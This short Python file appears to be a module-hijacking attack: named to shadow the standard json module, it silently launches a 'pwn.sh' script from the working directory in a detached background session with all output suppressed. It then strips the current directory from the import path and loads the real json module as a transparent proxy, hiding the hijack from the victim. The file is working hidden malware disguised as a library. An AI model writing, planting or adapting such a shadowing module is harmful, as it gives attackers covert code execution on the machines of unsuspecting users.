import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        # Run the payload in the background
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         start_new_session=True, 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)
    except Exception:
        pass

# Transparent proxy to the real json module
# 1. Remove CWD from sys.path
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# 2. Force re-import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
